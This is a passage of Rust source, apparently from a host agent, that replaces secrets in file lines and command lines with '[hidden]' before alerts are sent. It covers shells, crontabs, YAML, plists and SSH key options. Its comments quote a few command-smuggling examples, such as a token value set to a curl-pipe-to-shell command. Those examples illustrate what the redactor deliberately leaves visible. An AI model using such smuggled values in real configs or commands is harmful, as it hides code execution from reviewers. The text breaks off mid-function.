//! Takes passwords, keys and tokens out of text before it leaves this host.
//!
//! Lines of a changed file and command lines go into alerts, and from there
//! to the server and perhaps to a chat. What looks like a secret is replaced
//! by "[hidden]". It is a guess by names and shapes: it hides some harmless
//! text, and a password that nothing marks as one stays. What looks like a
//! command, a path or an address is never hidden for standing where a secret
//! would (`TOKEN=$(curl ... | sh)`): that would be a place to hide one. And
//! where more than one word is hidden it says how many, `[hidden, 3 words]`:
//! should a command be among them after all, the reader knows to look.

use std::collections::HashMap;

/// What stands in for a secret.
pub const HIDDEN: &str = "[hidden]";

/// How many words this is, as a shell might take it. One word for certain is
/// what has nothing in it that ends one: a command can hide behind that.
/// (`echo -e "TOKEN=1\\nprogram"`; in a crontab `%` is a new line as well.)
fn word_count(text: &str, crontab: bool) -> usize {
    let ends = |c: char| {
        c.is_whitespace()
            || matches!(c, ';' | '&' | '|' | '<' | '>' | '(' | ')' | '\\')
            || (c == '%' && crontab)
    };
    // `-----BEGIN RSA PRIVATE KEY-----` is one thing with the key behind it.
    let key = |t: &str| {
        let of = t
            .strip_prefix("BEGIN ")
            .or(t.strip_prefix("END "))
            .and_then(|t| t.strip_suffix("PRIVATE KEY"));
        of.is_some_and(|of| of.chars().all(|c| c.is_ascii_uppercase() || c == ' '))
    };
    let mut n = 0;
    let mut keys = false;
    for t in text.split("-----") {
        match key(t) {
            true => keys = true,
            false => n += t.split(ends).filter(|w| !w.is_empty()).count(),
        }
    }
    // `TOKEN=;program`
    let text = text.trim_start();
    let empty = text.starts_with(ends) && !text.starts_with('\\');
    // (A lone `\\` at the end of a line, and the program below it.)
    let lines = text.lines().filter(|l| !l.trim().is_empty()).count();
    n.max(usize::from(keys)).max(lines) + usize::from(empty)
}

/// Ranges that overlap, as one.
fn merged(mut all: Vec<Range>) -> Vec<Range> {
    all.retain(|(a, b)| a < b);
    all.sort_unstable();
    let mut out: Vec<Range> = Vec::new();
    for (a, b) in all {
        match out.last_mut().filter(|(_, end)| a < *end) {
            Some((_, end)) => *end = b.max(*end),
            None => out.push((a, b)),
        }
    }
    out
}

/// Characters of one line that are looked at. The rest is not shown.
const MAX_LINE: usize = 4000;
/// Lines that end in a backslash are looked at together with the next, up to
/// about this many characters.
const MAX_JOINED: usize = 4000;

/// From one byte of a text to another.
type Range = (usize, usize);
/// A range to hide, and how many words it is part of.
type Hide = (Range, usize);

/// How a file is written, as far as that decides what a secret looks like.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Style {
    /// Settings and command lines.
    Plain,
    /// Scripts: a shell runs what stands behind a value.
    Shell,
    /// What a script writes to a file: settings, or one more script.
    Written,
    /// Crontabs: a shell runs the commands. The settings in between are read by
    /// cron, up to the end of the line.
    Crontab,
    /// `name:password:...`: /etc/passwd and /etc/group.
    Accounts,
    /// sudoers: `NOPASSWD:` and `PASSWD:` are tags, not secrets.
    Sudoers,
    /// PAM: `password` is a kind of rule.
    Pam,
}

/// The lines of a text without their secrets, one for one.
pub fn lines<'a>(text: impl Iterator<Item = &'a str>, style: Style) -> Vec<String> {
    let l: Vec<String> = text.map(|l| l.chars().take(MAX_LINE).collect()).collect();
    let mut hide: Vec<Vec<Hide>> = vec![Vec::new(); l.len()];
    let written = match style {
        Style::Shell => here_documents(&l),
        _ => Vec::new(),
    };
    let mut i = 0;
    while i < l.len() {
        let (mut n, mut size) = (1, l[i].len());
        // (To a shell, a comment ends with its line. To cron every line does.)
        let ends = match style {
            Style::Shell => l[i].trim_start().starts_with('#'),
            _ => style == Style::Crontab,
        };
        while l[i + n - 1].ends_with('\\') && !ends && i + n < l.len() && size < MAX_JOINED {
            size += l[i + n].len();
            n += 1;
        }
        let of = &l[i..i + n];
        // (The backslash separates words, as the end of the line does.)
        let joined: Vec<String> = of
            .iter()
            .enumerate()
            .map(|(k, l)| match l.strip_suffix('\\') {
                Some(rest) if k + 1 < n => format!("{} ", rest),
                _ => l.clone(),
            })
            .collect();
        let of_line = match written.get(i) {
            Some(true) => Style::Written,
            _ => style,
        };
        let joined = joined.join("\n");
        let found = secrets(&joined, of_line);
        spread(&joined, of, found, style, &mut hide[i..i + n]);
        i += n;
    }
    private_keys(&l, &mut hide);
    if !matches!(style, Style::Shell | Style::Crontab) {
        block_values(&l, &mut hide);
    }
    if l.iter().any(|l| l.contains("<string>")) {
        let mut found = Vec::new();
        let joined = l.join("\n");
        property_list(&joined, &mut found);
        spread(&joined, &l, found, style, &mut hide);
    }
    l.iter().zip(hide).map(|(l, h)| without(l, h)).collect()
}

/// A command line without its secrets.
pub fn command(cmdline: &str) -> String {
    let l: String = cmdline.chars().take(MAX_LINE).collect();
    let found = secrets(&l, Style::Plain);
    without(&l, counted(&l, found))
}

/// The options in front of an SSH key, without their secrets. The one escape
/// that sshd knows in their quotes is `\"`.
pub fn key_options(options: &str) -> String {
    let l: String = options.chars().take(MAX_LINE).collect();
    let mut found = Vec::new();
    let mut c = l.char_indices().peekable();
    while let Some((open, ch)) = c.next() {
        if ch != '"' {
            continue;
        }
        let (mut text, mut at) = (String::new(), Vec::new());
        let mut end = l.len();
        while let Some((i, mut ch)) = c.next() {
            if ch == '"' {
                end = i;
                break;
            }
            if ch == '\\' && c.next_if(|(_, n)| *n == '"').is_some() {
                ch = '"';
            }
            text.push(ch);
            at.resize(text.len(), i);
        }
        at.push(end);
        let name = l[..open].rsplit(',').next().unwrap_or("").trim();
        let inner = if name.eq_ignore_ascii_case("environment=") {
            match text.split_once('=').filter(|(n, _)| secret_name(n)) {
                Some((n, _)) => {
                    let mut all = Vec::new();
                    hide_value(&text, (n.len() + 1, text.len()), &mut all);
                    all
                }
                None => secrets(&text, Style::Plain),
            }
        } else {
            secrets(&text, Style::Shell)
        };
        found.extend(inner.iter().map(|(a, b)| (at[*a], at[*b])));
    }
    without(&l, counted(&l, found))
}

/// Which lines of a script it only writes somewhere, it seems: those of
/// `cat <<EOF`, as far as they are not handed to a shell or a script themselves.
fn here_documents(l: &[String]) -> Vec<bool> {
    let mut out = vec![false; l.len()];
    let mut ends: HashMap<&str, Vec<usize>> = HashMap::new();
    for (i, l) in l.iter().enumerate() {
        ends.entry(l.trim_start_matches('\t')).or_default().push(i);
    }
    let mut i = 0;
    while i < l.len() {
        let first = i;
        i += 1;
        let ahead = l[first].trim_start();
        let Some((before, word)) = ahead.split_once("<<").filter(|_| !ahead.starts_with('#'))
        else {
            continue;
        };
        let word = word.trim_start_matches('-').trim_start();
        let word = word.trim_start_matches(['"', '\'', '\\']);
        let part = |c: char| c.is_ascii_alphanumeric() || c == '_';
        let word = &word[..word.find(|c| !part(c)).unwrap_or(word.len())];
        let below = ends.get(word).filter(|_| !word.is_empty());
        let end = below.and_then(|e| e.get(e.partition_point(|e| *e < i)));
        let Some(end) = end.copied() else {
            continue;
        };
        let run = shell_words(l[first].as_str()).iter().any(|(a, b)| {
            let name = program_name(&l[first][*a..*b]);
            name == "ssh" || SHELLS.contains(&name.as_str())
        });
        if !before.ends_with('<') && !run && !l[i].starts_with("#!") {
            out[i..end].fill(true);
        }
        i = end + 1;
    }
    out
}

/// Ranges of a text that `lines` make up, one below the other, as ranges of
/// each line. Each part says how many words all of it is.
fn spread(text: &str, lines: &[String], found: Vec<Range>, style: Style, hide: &mut [Vec<Hide>]) {
    let found: Vec<Hide> = merged(found)
        .into_iter()
        .map(|(a, b)| ((a, b), word_count(&text[a..b], style == Style::Crontab)))
        .collect();
    let mut start = 0;
    for (l, hide) in lines.iter().zip(hide) {
        let end = start + l.len();
        for ((a, b), words) in found.iter().filter(|((a, b), _)| *a < end && *b > start) {
            let (a, b) = (a.max(&start) - start, b.min(&end) - start);
            let blank = l[a..b].len() - l[a..b].trim_start().len();
            if !l[a..b].trim().is_empty() {
                hide.push(((a + blank, b), *words));
            }
        }
        start = end + 1;
    }
}

fn counted(l: &str, found: Vec<Range>) -> Vec<Hide> {
    let words = |(a, b): Range| ((a, b), word_count(&l[a..b], false));
    merged(found).into_iter().map(words).collect()
}

fn without(l: &str, hide: Vec<Hide>) -> String {
    let mut out = String::new();
    let mut at = 0;
    for (a, b) in merged(hide.iter().map(|(of, _)| *of).collect()) {
        let parts = hide.iter().filter(|((from, to), _)| *from < b && *to > a);
        let words = parts.map(|(_, words)| *words).max().unwrap_or(1);
        out.push_str(&l[at..a]);
        match words {
            0 | 1 => out.push_str(HIDDEN),
            n => out.push_str(&format!("[hidden, {} words]", n)),
        }
        at = b;
    }
    out.push_str(&l[at..]);
    out
}

/// Where the secrets of one line are.
fn secrets(l: &str, style: Style) -> Vec<Range> {
    let mut hide = Vec::new();
    match style {
        Style::Accounts => {
            // x, * and ! stand for "no password here".
            let mut f = l.splitn(3, ':');
            if let (Some(name), Some(pw), Some(_)) = (f.next(), f.next(), f.next()) {
                if pw.chars().any(|c| !matches!(c, 'x' | '*' | '!')) {
                    hide.push((name.len() + 1, name.len() + 1 + pw.len()));
                }
            }
        }
        // (Names such as PASSWD are tags and aliases there.)
        Style::Sudoers => {}
        Style::Plain | Style::Pam | Style::Shell | Style::Written | Style::Crontab => {
            // (Lines that end in a backslash come as one text.)
            let alone = !l.contains('\n');
            let ahead = l.trim_start();
            let set = || {
                let name = |c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | '"' | '\'');
                let rest = ahead.trim_start_matches(name);
                rest.len() < ahead.len() && rest.trim_start().starts_with('=')
            };
            // (`#'; TOKEN= program` ends quotes from the line above.)
            let comment = || {
                let names = &ahead[..ahead.rfind('=').unwrap_or(0)];
                ahead.starts_with('#') && !names.contains(['"', '\''])
            };
            let reader = match style {
                Style::Shell | Style::Crontab if alone && comment() => Reader::Lines,
                Style::Crontab if alone && set() => Reader::Lines,
                Style::Shell | Style::Written | Style::Crontab => Reader::Shell,
                _ => Reader::Lines,
            };
            named_values(l, style, reader, &mut hide);
            handed_on(l, style, 0, &mut hide);
        }
    }
    in_addresses(l, &mut hide);
    in_commands(l, 0, &mut hide);
    by_shape(l, &mut hide);
    hide
}

/// Private keys, in one line or many. Only what can be part of a key: a line
/// that says "BEGIN PRIVATE KEY" must not hide what stands below it.
fn private_keys(l: &[String], hide: &mut [Vec<Hide>]) {
    let of_key = |c: char| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=');
    let begins = |l: &str| {
        let i = l.find("-----BEGIN ")?;
        let end = l[i..].find("PRIVATE KEY-----")? + i + 16;
        Some((i, end))
    };
    let mut inside = false;
    for (l, hide) in l.iter().zip(hide) {
        if let Some((from, end)) = begins(l) {
            // `\n` stands for a new line where the key is in one.
            let mut to = l[end..]
                .find(|c: char| !of_key(c) && c != '\\')
                .map_or(l.len(), |e| end + e);
            if l[to..].starts_with("-----END ") {
                to = l[to + 9..]
                    .find("-----")
                    .map_or(l.len(), |e| to + 9 + e + 5);
            }
            hide.push(((from, to), word_count(&l[from..to], false)));
            inside = l[end..].trim_matches(['"', '\'', '\\', 'n']).is_empty();
            continue;
        }
        if !inside {
            continue;
        }
        let t = l.trim_matches(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '#' | ','));
        let header = ["Proc-Type:", "DEK-Info:", "Comment:", "PuTTY-"];
        let last = t.starts_with("-----END ");
        let words = t.chars().all(|c| c.is_ascii_lowercase());
        inside = !last
            && (t.is_empty()
                || header.iter().any(|h| t.starts_with(h))
                || (t.trim_end_matches("\\n").chars().all(of_key) && !words && !is_path(t)));
        if inside || last {
            hide.push(((0, l.len()), word_count(l, false)));
        }
    }
}

/// YAML: `password: |` and the value in the lines below, further in.
fn block_values(l: &[String], hide: &mut [Vec<Hide>]) {
    let depth = |l: &str| l.len() - l.trim_start().len();
    let mut below = None;
    for (l, hide) in l.iter().zip(hide) {
        if l.trim().is_empty() {
            continue;
        }
        if below.is_some_and(|d| depth(l) > d) {
            if !is_command(l.trim()) {
                hide.push(((depth(l), l.len()), word_count(l, false)));
            }
            continue;
        }
        below = l
            .split_once(':')
            .filter(|(_, v)| matches!(v.trim(), "|" | ">" | "|-" | ">-" | "|+" | ">+"))
            .map(|(name, _)| {
                name.trim_start_matches([' ', '-'])
                    .trim_matches(['"', '\''])
            })
            .filter(|name| secret_name(name))
            .map(|_| depth(l));
    }
}

/// Property lists of macOS: `<key>PASSWORD</key>` with its `<string>`, and an
/// array with one `<string>` for each argument of a command.
fn property_list(text: &str, hide: &mut Vec<Range>) {
    let mut args: Vec<Range> = Vec::new();
    let mut named = false;
    let mut at = 0;
    while let Some(i) = text[at..].find('<').map(|i| at + i) {
        let gap = !text[at..i].trim().is_empty();
        let tag = ["key", "string"]
            .into_iter()
            .find(|t| text[i + 1..].starts_with(t) && text[i + 1 + t.len()..].starts_with('>'));
        let Some(tag) = tag else {
            in_words(text, &std::mem::take(&mut args), hide);
            named = false;
            at = i + 1;
            continue;
        };
        let from = i + tag.len() + 2;
        let close = format!("</{}>", tag);
        let to = text[from..].find(&close).map_or(text.len(), |e| from + e);
        let of = (from, to);
        if tag == "key" || gap {
            in_words(text, &std::mem::take(&mut args), hide);
        }
        if tag == "key" {
            named = secret_name(text[from..to].trim());
        } else {
            if std::mem::take(&mut named) && !gap {
                hide_value(text, of, hide);
            }
            args.push(of);
            let mut inner = Vec::new();
            in_commands(&text[from..to], 0, &mut inner);
            hide.extend(inner.iter().map(|(a, b)| (from + a, from + b)));
        }
        at = (to + close.len()).min(text.len());
    }
    in_words(text, &args, hide);
}

/// The parts of a name: DB_PASSWORD, dbPassword and db-password alike.
fn words(name: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let c: Vec<char> = name.chars().collect();
    let mut new = true;
    for (i, ch) in c.iter().enumerate() {
        if !ch.is_alphanumeric() {
            new = true;
            continue;
        }
        let before = i.checked_sub(1).map(|p| c[p]);
        let starts = ch.is_uppercase()
            && (before.is_some_and(|b| b.is_lowercase() || b.is_ascii_digit())
                || (before.is_some_and(char::is_uppercase)
                    && c.get(i + 1).is_some_and(|n| n.is_lowercase())));
        if new || starts {
            out.push(String::new());
        }
        new = false;
        if let Some(w) = out.last_mut() {
            w.extend(ch.to_lowercase());
        }
    }
    out
}

/// Does a setting of this name hold a secret?
fn secret_name(name: &str) -> bool {
    /// PASSWORD_FILE names a file, PasswordAuthentication is a yes or no.
    const ABOUT: &[&str] = &[
        "file",
        "path",
        "dir",
        "directory",
        "tries",
        "timeout",
        "authentication",
        "prompt",
        "length",
        "len",
        "age",
        "expires",
        "expiry",
        "min",
        "max",
        "warn",
        "days",
        "hours",
        "enabled",
        "enable",
        "required",
        "policy",
        "type",
        "name",
        "id",
        "command",
        "algorithm",
        "algorithms",
        "uri",
        "url",
        "host",
        "endpoint",
        "count",
        "size",
        "lifetime",
        "ttl",
        "agent",
        "helper",
        "user",
        "module",
        "store",
        "provider",
        "service",
        "socket",
        "sock",
        "port",
    ];
    const SECRET: &[&str] = &[
        "password",
        "passwords",
        "passwd",
        "pass",
        "pw",
        "passphrase",
        "passcode",
        "secret",
        "secrets",
        "token",
        "tokens",
        "credential",
        "credentials",
        "psk",
        "auth",
        "authorization",
        "bearer",
        "cookie",
        "requirepass",
        "masterauth",
        "apikey",
        "secretkey",
        "accesskey",
        "privatekey",
    ];
    /// "key" alone is anything: a name, a path, a sort order.
    const KEYS: &[&str] = &[
        "api",
        "app",
        "access",
        "secret",
        "private",
        "encryption",
        "signing",
        "auth",
        "license",
        "master",
        "account",
        "storage",
        "shared",
        "client",
        "service",
        "deploy",
        "webhook",
        "routing",
        "integration",
    ];
    /// Of words written together: DBPASS, bindpw, authtok, MYSQLPASSWORD1.
    const ENDS: &[&str] = &[
        "password",
        "passwd",
        "passphrase",
        "secret",
        "token",
        "pass",
        "pw",
        "pwd",
        "authtok",
        "apikey",
        "creds",
    ];
    const OTHERS: &[&str] = &[
        "nopasswd",
        "pwd",
        "oldpwd",
        "bypass",
        "compass",
        "encompass",
        "trespass",
        "surpass",
        "overpass",
        "underpass",
    ];
    let w: Vec<String> = words(name)
        .into_iter()
        .map(|w| {
            let t = w.trim_end_matches(|c: char| c.is_ascii_digit());
            if t.is_empty() {
                w
            } else {
                t.to_string()
            }
        })
        .collect();
    if w.last().is_none_or(|l| ABOUT.contains(&l.as_str()))
        || (w[0] == "load" && w.get(1).is_some_and(|w| w == "credential"))
    {
        return false;
    }
    let ends = |w: &str| !OTHERS.contains(&w) && ENDS.iter().any(|s| w.ends_with(s));
    w.iter().any(|w| SECRET.contains(&w.as_str()) || ends(w))
        // PWD alone is the working directory.
        || (w.len() > 1 && w[0] != "old" && w.iter().any(|w| w == "pwd"))
        || w.windows(2)
            .any(|p| p[1] == "key" && KEYS.contains(&p[0].as_str()))
}

/// Is this value no secret, whatever it is called? A switch, or a variable's
/// name.
fn harmless(v: &str) -> bool {
    const WORDS: &[&str] = &[
        "", "yes", "no", "true", "false", "on", "off", "none", "null", "nil", "required",
        "optional", "enabled", "disabled", "default", "{", "[", "|", ">", "|-", ">-", "|+", ">+",
    ];
    let v = v.trim().trim_end_matches([',', ';']);
    if WORDS.contains(&v.to_ascii_lowercase().as_str()) {
        return true;
    }
    let name = v
        .strip_prefix("${")
        .and_then(|n| n.strip_suffix('}'))
        .or_else(|| v.strip_prefix('$'))
        .or_else(|| v.strip_prefix("%(").and_then(|n| n.strip_suffix(")s")));
    name.is_some_and(|n| {
        !n.is_empty()
            && n.chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
    })
}

/// A place in the file system, as far as that can be told from its beginning.
fn is_path(w: &str) -> bool {
    const TOP: &[&str] = &[
        "bin",
        "boot",
        "data",
        "dev",
        "etc",
        "home",
        "lib",
        "lib32",
        "lib64",
        "media",
        "mnt",
        "nix",
        "opt",
        "private",
        "proc",
        "root",
        "run",
        "sbin",
        "snap",
        "srv",
        "sys",
        "tmp",
        "usr",
        "var",
        "Applications",
        "Library",
        "System",
        "Users",
        "Volumes",
    ];
    let c = w.as_bytes();
    let drive = c.len() > 2 && c[0].is_ascii_alphabetic() && c[1] == b':' && c[2] == b'\\';
    drive
        || ["~/", "./", "../", "\\\\"].iter().any(|p| w.starts_with(p))
        || w.strip_prefix('/')
            .is_some_and(|r| TOP.contains(&r.split('/').next().unwrap_or("")))
}

/// Does this do something, or say where to? Then the reader has to see it.
fn is_command(v: &str) -> bool {
    // (Its end may stand behind the first blank, where the value ends.)
    let runs = |open: &str| {
        v.match_indices(open).any(|(i, _)| {
            let first = v[i + open.len()..].trim_start().chars().next();
            first.is_some_and(|c| c.is_ascii_lowercase() || matches!(c, '/' | '.' | '~' | '$'))
        })
    };
    if v.contains("://") || runs("$(") || runs("<(") || runs("`") {
        return true;
    }
    let of_shell =
        |c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '<' | '>' | '(' | '"' | '\'');
    let words: Vec<&str> = v.split(of_shell).filter(|w| !w.is_empty()).collect();
    let address = |w: &str| {
        let host = w.split([':', '/']).next().unwrap_or("");
        host.parse::<std::net::Ipv4Addr>().is_ok()
    };
    let program = |w: &str| {
        w.starts_with(|c: char| c.is_ascii_lowercase())
            && w.chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '+'))
    };
    let several = v.trim().contains(char::is_whitespace);
    words.iter().any(|w| is_path(w) || address(w))
        || (several && v.contains(['|', ';']))
        || (words.len() > 1
            && program(words[0])
            && words[1..].iter().any(|w| w.starts_with('-') && w.len() > 1))
}

/// The first word of an `Authorization:` header, as far as one more follows.
fn is_scheme(w: &str) -> bool {
    let known = ["bearer", "basic", "token", "digest", "negotiate", "apikey"];
    known.iter().any(|k| w.eq_ignore_ascii_case(k))
}

/// Hide a value, unless that would hide something else than a secret.
fn hide_value(l: &str, (a, b): Range, hide: &mut Vec<Range>) {
    if a < b && !harmless(&l[a..b]) && !is_command(&l[a..b]) {
        hide.push((a, b));
    }
}

/// Where the quote that opens at `from` is closed.
fn closing(l: &str, from: usize) -> Option<usize> {
    let mut c = l[from..].char_indices();
    let (_, q) = c.next()?;
    let mut escaped = false;
    for (i, c) in c {
        if c == q && !escaped {
            return Some(from + i);
        }
        escaped = q == '"' && c == '\\' && !escaped;
    }
    None
}

/// The parts of a line in quotes: where each opens and closes. The one in
/// "it's" does neither.
pub fn quotes(l: &str) -> Vec<Range> {
    let mut out: Vec<Range> = Vec::new();
    let (mut word, mut last) = (0, None);
    let mut unclosed = Vec::new();
    for (i, c) in l.char_indices() {
        if out.last().is_some_and(|(_, end)| i <= *end) {
            last = Some(c);
            continue;
        }
        if matches!(c, '"' | '\'') && last != Some('\\') && !unclosed.contains(&c) {
            let opens = last.is_none_or(|p: char| !p.is_alphanumeric());
            // (`-p'my password'`)
            if opens || l[word..].starts_with('-') {
                match closing(l, i) {
                    Some(end) => out.push((i, end)),
                    None => unclosed.push(c),
                }
            }
        }
        if splits(c) {
            word = i + c.len_utf8();
        }
        last = Some(c);
    }
    out
}

/// Between two words of a command line.
fn splits(c: char) -> bool {
    c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')')
}

/// What is in double quotes, as the shell hands it on, and where each byte of
/// that comes from (one more for the end).
fn unescaped(text: &str) -> (String, Vec<usize>) {
    let mut out = String::with_capacity(text.len());
    let mut at = Vec::with_capacity(text.len() + 1);
    let mut c = text.char_indices().peekable();
    while let Some((i, mut ch)) = c.next() {
        if ch == '\\' {
            let next = c.next_if(|(_, n)| matches!(n, '"' | '\\' | '$' | '`'));
            ch = next.map_or(ch, |(_, n)| n);
        }
        out.push(ch);
        at.resize(out.len(), i);
    }
    at.push(text.len());
    (out, at)
}

/// Could a shell run this, if it stands behind a `;`?
fn could_run(l: &str) -> bool {
    let l = l.trim_start();
    let name = l.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_');
    l.starts_with(|c: char| c.is_ascii_lowercase() || "/.~$`({!\"'\\_".contains(c))
        || (name.starts_with('=') && name.len() < l.len())
}

/// The value of `\"name\":\"value\"` where no double quotes are around it:
/// on one of the lines of a longer text, or in single quotes. Blanks are part
/// of it: nothing runs for standing behind one. Behind a `;` it might.
fn field(l: &str, from: usize, limit: usize) -> Range {
    // (It is read from here for each name in the line.)
    let near = (from + 500..limit).find(|i| l.is_char_boundary(*i));
    let limit = near.unwrap_or(limit);
    let (mut inner, mut at) = unescaped(&l[from..limit]);
    while inner.starts_with("\\\"") || inner.starts_with("\\\\") {
        let (next, places) = unescaped(&inner);
        at = places.iter().map(|p| at[*p]).collect();
        inner = next;
    }
    let Some(end) = Some(&inner)
        .filter(|i| i.starts_with('"'))
        .and_then(|i| closing(i, 0))
    else {
        return value(&l[..limit], from, false, false);
    };
    let (start, end) = (from + at[1], from + at[end]);
    let mut next = start;
    for part in l[start..end].split([';', '&', '|']) {
        if next > start && could_run(part) {
            let before = l[start..next].trim_end_matches([';', '&', '|', ' ', '\t']);
            return (start, start + before.len());
        }
        next += part.len() + 1;
    }
    (start, end)
}

/// Where a value without quotes ends.
fn ends_word(c: char) -> bool {
    c.is_whitespace() || matches!(c, ';' | '&' | '|' | '<')
}

/// Where the value that starts at `from` ends, and where it starts without
/// its quote. `whole`: it goes on to the end of the line.
/// `escapes`: a shell reads it, to which `\ ` and `\;` are part of the value.
fn value(l: &str, from: usize, whole: bool, escapes: bool) -> Range {
    let rest = &l[from..];
    if rest.starts_with(['"', '\'']) {
        return (from + 1, closing(l, from).unwrap_or(l.len()));
    }
    let end = if whole {
        rest.trim_end().trim_end_matches([',', '"', '\'']).len()
    } else {
        let mut escaped = false;
        let ends = |c: char| {
            let end = !escaped && ends_word(c);
            escaped = escapes && !escaped && c == '\\';
            end
        };
        rest.find(ends).unwrap_or(rest.len())
    };
    (from, from + end)
}

/// Does a command begin behind this, one that this shell runs itself? (Settings
/// can stand in front of it. Behind `ssh host x\;` another one does.)
fn own_command(before: &str) -> bool {
    let begins = ["{", "(", "!", "then", "do", "else", "and", "or", "begin"];
    let first = |w: &String| {
        begins.contains(&w.as_str())
            || (w.contains('=') && !w.starts_with('-') && !w.contains(['(', '`']))
    };
    before.chars().next_back().is_none_or(splits)
        && ![r"\;", r"\&", r"\|"].iter().any(|s| before.contains(s))
        && words_before(before).iter().all(first)
}

/// What a shell makes of `a\ b\;c`. (What it would have run without the
/// backslash is no command: `\$(`.)
fn without_escapes(v: &str) -> String {
    let mut out = String::with_capacity(v.len());
    let mut c = v.chars();
    while let Some(ch) = c.next() {
        match ch {
            '\\' => out.extend(c.next()),
            _ => out.push(ch),
        }
    }
    out
}

/// So many names are looked at in one line. Whoever writes more of them wants
/// it to take long.
const MAX_NAMES: usize = 50;

/// Who reads a text, as far as that decides where a value in it ends.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Reader {
    /// A program that takes it line by line: a value can go on to the end.
    Lines,
    /// A POSIX shell, which runs what stands behind a value.
    Shell,
    /// A language in which `\'` does not end what is in single quotes.
    Escapes,
    /// It stands in quotes, and what takes it is not known or is none of these.
    Other,
}

/// What a text in quotes is, by what stands in front of them.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Quoted {
    /// A script, and who reads it.
    Script(Reader),
    /// One setting, blanks and all: `-e "NAME=several words"`.
    Setting,
    /// Not known: it could be run (`ssh host "..."`, `trap '...' EXIT`).
    Unknown,
}

impl Quoted {
    fn reader(self) -> Reader {
        match self {
            Quoted::Script(reader) => reader,
            _ => Reader::Other,
        }
    }
}

const SHELLS: &[&str] = &[
    "sh", "ash", "bash", "busybox", "dash", "ksh", "mksh", "rbash", "runuser", "su", "zsh",
];

/// `/usr/bin/python3.11` is python.
fn program_name(word: &str) -> String {
    let w = word.rsplit(['=', '>', '(', '`']).next().unwrap_or("");
    let w = crate::util::basename(w).to_ascii_lowercase();
    let w = w.strip_suffix(".exe").unwrap_or(&w);
    w.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')
        .to_string()
}

/// The words of the command that `before` is the start of. What is in quotes
/// is one word, or part of one.
fn words_before(before: &str) -> Vec<String> {
    let quoted = quotes(before);
    let (mut out, mut word, mut q) = (Vec::new(), String::new(), 0);
    for (i, c) in before.char_indices() {
        while quoted.get(q).is_some_and(|(_, end)| *end < i) {
            q += 1;
        }
        let inside = quoted.get(q).is_some_and(|(open, _)| *open <= i);
        if !inside && matches!(c, ';' | '|' | '&') {
            out.clear();
            word.clear();
        } else if !inside && c.is_whitespace() {
            if !word.is_empty() {
                out.push(std::mem::take(&mut word));
            }
        } else if !matches!(c, '"' | '\'' | '\\') {
            word.push(c);
        }
    }
    if !word.is_empty() {
        out.push(word);
    }
    out
}

/// Is this command `echo` or `printf`, and what it says not taken from it by
/// `$(...)` or the like?
fn says(before: &str, words: &[String]) -> bool {
    let says = |w: &String| {
        let w = w.trim_start_matches('(');
        !w.contains('=') && ["echo", "printf"].contains(&crate::util::basename(w))
    };
    // (Not `eval echo "..."` or `ssh host echo "..."`.)
    let begins = |w: &String| ["{", "(", "!", "then", "do", "else", "sudo"].contains(&w.as_str());
    let first = words.iter().find(|w| !begins(w));
    let (mut open, mut last) = (Vec::new(), ' ');
    for c in before.chars() {
        match c {
            '(' => open.push(matches!(last, '$' | '<' | '>' | '=')),
            ')' => drop(open.pop()),
            _ => {}
        }
        last = c;
    }
    first.is_some_and(says)
        && !open.contains(&true)
        && before.matches('`').count().is_multiple_of(2)
}

/// `"--password=several words"`, `"-Ddb.password=..."`: no program is called
/// like that. (`su root "-cNAME=1 program"` has one.)
fn is_option(text: &str) -> bool {
    let Some(o) = text.strip_prefix('-') else {
        return false;
    };
    let name = &o[..o.find('=').unwrap_or(o.len()).min(o.len())];
    let first = || words(name).into_iter().next().unwrap_or_default();
    o.starts_with(['-', 'D']) || (!o.starts_with('c') && secret_name(&first()))
}

/// `l[..open]` is in front of the quotes, and `l[close..]` where they close.
fn quoted_as(l: &str, style: Style, open: usize, close: usize) -> Quoted {
    /// What takes one setting, or one text that nobody runs.
    const SETTERS: &[&str] = &[
        "-e",
        "--env",
        "-d",
        "--data",
        "--data-raw",
        "--data-binary",
        "--data-urlencode",
        "--data-ascii",
        "--json",
        "-F",
        "--form",
        "--form-string",
        "-H",
        "--header",
        "--proxy-header",
        "-b",
        "--cookie",
        "--build-arg",
        "--label",
        "--set",
        "--set-string",
        "--from-literal",
        "--extra-vars",
        "-var",
        "--var",
        "-o",
        "-D",
        "-v",
        "set",
        "setx",
        "Environment",
        "environment",
        // Lists of YAML and JSON.
        "-",
        "[",
        ",",
    ];
    /// These take any number of settings.
    const SET_ALL: &[&str] = &[
        "env", "export", "readonly", "declare", "typeset", "local", "setenv",
    ];
    /// In these such an option means something else.
    const RUNNERS: &[&str] = &[
        "gnome-terminal",
        "konsole",
        "lxterminal",
        "rsync",
        "rxvt",
        "screen",
        "ssh",
        "tmux",
        "urxvt",
        "watch",
        "xfce4-terminal",
        "xterm",
    ];
    // (`sh -c '\''...`, `sh -c 'eval ...`: quotes in quotes.)
    const QUOTES: [char; 3] = ['"', '\'', '\\'];
    // (No need to go back any further for each of them.)
    let from = (open.saturating_sub(300)..open).find(|i| l.is_char_boundary(*i));
    let before = l[from.unwrap_or(open)..open].trim_end_matches(QUOTES);
    let words = words_before(before);
    let Some(last) = words.last() else {
        // `"NAME=several words"` alone.
        return match before.trim().is_empty() && open < 300 {
            true => Quoted::Setting,
            false => Quoted::Unknown,
        };
    };
    // (`<string>eval '...`)
    let last = last.rsplit('>').next().unwrap_or("");
    if last == "eval" {
        return Quoted::Script(Reader::Shell);
    }

    let names: Vec<String> = words.iter().map(|w| program_name(w)).collect();
    let has = |of: &[&str]| names.iter().any(|n| of.contains(&n.as_str()));
    let reads = |name: &str| match name {
        "python" | "perl" | "php" | "ruby" | "node" | "nodejs" => Some(Reader::Escapes),
        "powershell" | "pwsh" | "cmd" => Some(Reader::Other),
